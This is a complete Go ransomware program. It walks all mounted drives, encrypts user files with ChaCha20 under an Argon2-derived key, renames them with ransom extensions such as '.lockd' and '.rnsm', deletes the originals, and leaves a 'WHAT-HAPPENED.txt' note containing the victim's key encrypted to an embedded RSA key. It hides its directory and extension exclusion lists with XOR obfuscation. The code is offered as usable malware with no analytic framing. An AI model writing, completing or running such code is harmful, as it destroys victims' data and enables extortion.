package main

import (
	crand "crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	_ "embed"
	"encoding/base64"
	"encoding/hex"
	"encoding/pem"
	"fmt"
	"math/rand"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"time"

	"github.com/shirou/gopsutil/disk"
	"golang.org/x/crypto/argon2"
	"golang.org/x/crypto/chacha20"
)

//go:embed public_key.pem
var publicKeyPEM []byte

const xorKey = 0x5A

var blacklistDirsWindows = obfuscateStrings([]string{
	"appdata", "application data", "boot", "google", "mozilla", "program files", "program files (x86)",
	"programdata", "system volume information", "tor browser", "windows.old", "intel", "msocache",
	"perflogs", "x64dbg", "public", "all users", "default", "$recycle.bin", "config.msi",
	"$windows.~bt", "$windows.~ws", "steam", "steamapps", "windows", "temp", "$winreagent",
})

var blacklistDirsUnix = obfuscateStrings([]string{
	"/etc", "/bin", "/sbin", "/usr", "/var", "/boot", "/dev", "/lib", "/lib64", "/proc", "/sys",
	"/root", "/tmp", "/run",
})

var blacklistExtensions = obfuscateStrings([]string{
	".386", ".adv", ".ani", ".bat", ".bin", ".cab", ".cmd", ".com", ".cpl", ".cur", ".deskthemepack",
	".diagcab", ".diagcfg", ".diagpkg", ".dll", ".drv", ".exe", ".hlp", ".icl", ".icns", ".ico",
	".ics", ".idx", ".ldf", ".lnk", ".mod", ".mpa", ".msc", ".msp", ".msstyles", ".msu", ".nls",
	".nomedia", ".ocx", ".prf", ".ps1", ".rom", ".rtp", ".scr", ".shs", ".spl", ".sys", ".theme",
	".themepack", ".wpx", ".lock", ".key", ".hta", ".msi", ".pdb",
})

func obfuscateStrings(strs []string) []string {
	result := make([]string, len(strs))
	for i, s := range strs {
		obf := make([]byte, len(s))
		for j, b := range []byte(s) {
			obf[j] = b ^ xorKey
		}
		result[i] = string(obf)
	}
	return result
}

func deobfuscateString(s string) string {
	res := make([]byte, len(s))
	for i, b := range []byte(s) {
		res[i] = b ^ xorKey
	}
	return string(res)
}

func generateRandomExt() string {
	exts := []string{".xyzx", ".encr", ".lockd", ".cryptx", ".rnsm"}
	seedBytes := make([]byte, 8)
	if _, err := rand.Read(seedBytes); err != nil {
		seed := time.Now().UnixNano()
		rand.Seed(seed)
	} else {
		var seed int64
		for i := 0; i < 8; i++ {
			seed |= int64(seedBytes[i]) << (uint(i) * 8)
		}
		rand.Seed(seed)
	}
	return exts[rand.Intn(len(exts))]
}

func Chacha20Worker(input, key, nonce []byte) []byte {
	cipher, err := chacha20.NewUnauthenticatedCipher(key, nonce)
	if err != nil {
		panic(err)
	}
	encryptedData := make([]byte, len(input))
	cipher.XORKeyStream(encryptedData, input)
	return encryptedData
}

func encryptFile(filePath string, key []byte, ext string) error {
	fileContent, err := os.ReadFile(filePath)
	if err != nil {
		return err
	}

	nonce := make([]byte, chacha20.NonceSize)
	rand.Read(nonce)

	encryptedData := Chacha20Worker(fileContent, key, nonce)
	encryptedData = append(nonce, encryptedData...)

	outputFile := strings.TrimSuffix(filePath, filepath.Ext(filePath)) + strings.ToLower(filepath.Ext(filePath)) + ext
	if err := os.WriteFile(outputFile, encryptedData, 0644); err != nil {
		return err
	}

	return os.Remove(filePath)
}

func diskhd() ([]string, error) {
	partitions, err := disk.Partitions(true)
	if err != nil {
		return nil, err
	}
	var mountPoints []string
	for _, p := range partitions {
		mountPoints = append(mountPoints, p.Mountpoint)
	}
	return mountPoints, nil
}

func countFiles(folderPath string) int {
	count := 0
	filepath.Walk(folderPath, func(path string, info os.FileInfo, err error) error {
		if err != nil {
			return nil
		}
		if !info.IsDir() {
			extLower := strings.ToLower(filepath.Ext(path))
			for _, excludedExt := range blacklistExtensions {
				if extLower == deobfuscateString(excludedExt) {
					return nil
				}
			}
			count++
		}
		return nil
	})
	return count
}

func updateProgress(completed, total int) {
	const barWidth = 50
	percent := float64(completed) / float64(total) * 100
	filled := int(float64(barWidth) * (float64(completed) / float64(total)))
	bar := strings.Repeat("█", filled) + strings.Repeat(" ", barWidth-filled)
	// Print to console with carriage return to overwrite the previous line
	fmt.Printf("\rProgress: [%s] %.2f%% (%d/%d)", bar, percent, completed, total)
	if completed == total {
		fmt.Println() // Newline at the end
	}
}

func encryptFilesInFolder(folderPath string, key []byte, response, ext string, wg *sync.WaitGroup, progressChan chan int) {
	defer wg.Done()

	var blacklistDirs []string
	if runtime.GOOS == "windows" {
		blacklistDirs = blacklistDirsWindows
	} else {
		blacklistDirs = blacklistDirsUnix
	}

	folderLower := strings.ToLower(folderPath)
	for _, excludedDir := range blacklistDirs {
		deobfDir := deobfuscateString(excludedDir)
		if strings.HasPrefix(folderLower, deobfDir) || strings.Contains(folderLower, "/"+deobfDir+"/") {
			return
		}
	}

	files, err := os.ReadDir(folderPath)
	if err != nil {
		return
	}

	instructionsWritten := false
	var localWG sync.WaitGroup
	for _, file := range files {
		filePath := filepath.Join(folderPath, file.Name())
		if file.IsDir() {
			localWG.Add(1)
			go encryptFilesInFolder(filePath, key, response, ext, &localWG, progressChan)
		} else {
			if !instructionsWritten {
				txtFilePath := filepath.Join(folderPath, "WHAT-HAPPENED.txt")
				if err := os.WriteFile(txtFilePath, []byte(response), 0644); err == nil {
					instructionsWritten = true
				}
			}

			extLower := strings.ToLower(filepath.Ext(filePath))
			for _, excludedExt := range blacklistExtensions {
				if extLower == deobfuscateString(excludedExt) {
					continue
				}
			}

			localWG.Add(1)
			go func(path string) {
				defer localWG.Done()
				if err := encryptFile(path, key, ext); err != nil {
					return
				}
				progressChan <- 1
			}(filePath)
		}
	}
	localWG.Wait()
}

func main() {
	if len(os.Args) < 2 {
		fmt.Println("Error: Packer key required as argument")
		os.Exit(1)
	}

	packerKey := os.Args[1]
	keyBytes, err := hex.DecodeString(packerKey)
	if err != nil {
		fmt.Println("Error: Invalid hex-encoded packer key")
		os.Exit(1)
	}

	salt := make([]byte, 16)
	if _, err := rand.Read(salt); err != nil {
		fmt.Println("Error: Failed to generate salt")
		os.Exit(1)
	}

	key := argon2.IDKey(keyBytes, salt, 1, 64*1024, 4, 32)

	mountPoints, err := diskhd()
	if err != nil {
		fmt.Println("Error: Failed to get mount points")
		os.Exit(1)
	}

	if len(publicKeyPEM) == 0 {
		fmt.Println("Error: public_key.pem is empty or not embedded")
		os.Exit(1)
	}

	block, rest := pem.Decode(publicKeyPEM)
	if block == nil || len(rest) > 0 {
		fmt.Println("Error: Failed to decode public key PEM")
		os.Exit(1)
	}
	publicKey, err := x509.ParsePKIXPublicKey(block.Bytes)
	if err != nil {
		fmt.Println("Error: Failed to parse public key")
		os.Exit(1)
	}
	rsaPublicKey, ok := publicKey.(*rsa.PublicKey)
	if !ok {
		fmt.Println("Error: Public key is not an RSA key")
		os.Exit(1)
	}

	machineInfo := fmt.Sprintf("The machine ID: %s @%s\nYour Key is: %s\nSalt: %s",
		func() string { u, _ := user.Current(); return u.Username }(),
		func() string { h, _ := os.Hostname(); return h }(),
		hex.EncodeToString(key),
		hex.EncodeToString(salt))

	response, err := rsa.EncryptPKCS1v15(crand.Reader, rsaPublicKey, []byte(machineInfo))
	if err != nil {
		fmt.Println("Error: Failed to encrypt machine info")
		os.Exit(1)
	}
	b64Response := base64.StdEncoding.EncodeToString(response)

	ext := generateRandomExt()

	totalFiles := 0
	for _, rootDir := range mountPoints {
		totalFiles += countFiles(rootDir)
	}

	progressChan := make(chan int, totalFiles)
	go func() {
		completed := 0
		for range progressChan {
			completed++
			updateProgress(completed, totalFiles)
		}
	}()

	var wg sync.WaitGroup
	for _, rootDir := range mountPoints {
		wg.Add(1)
		go encryptFilesInFolder(rootDir, key, b64Response, ext, &wg, progressChan)
	}
	wg.Wait()
	close(progressChan)
}
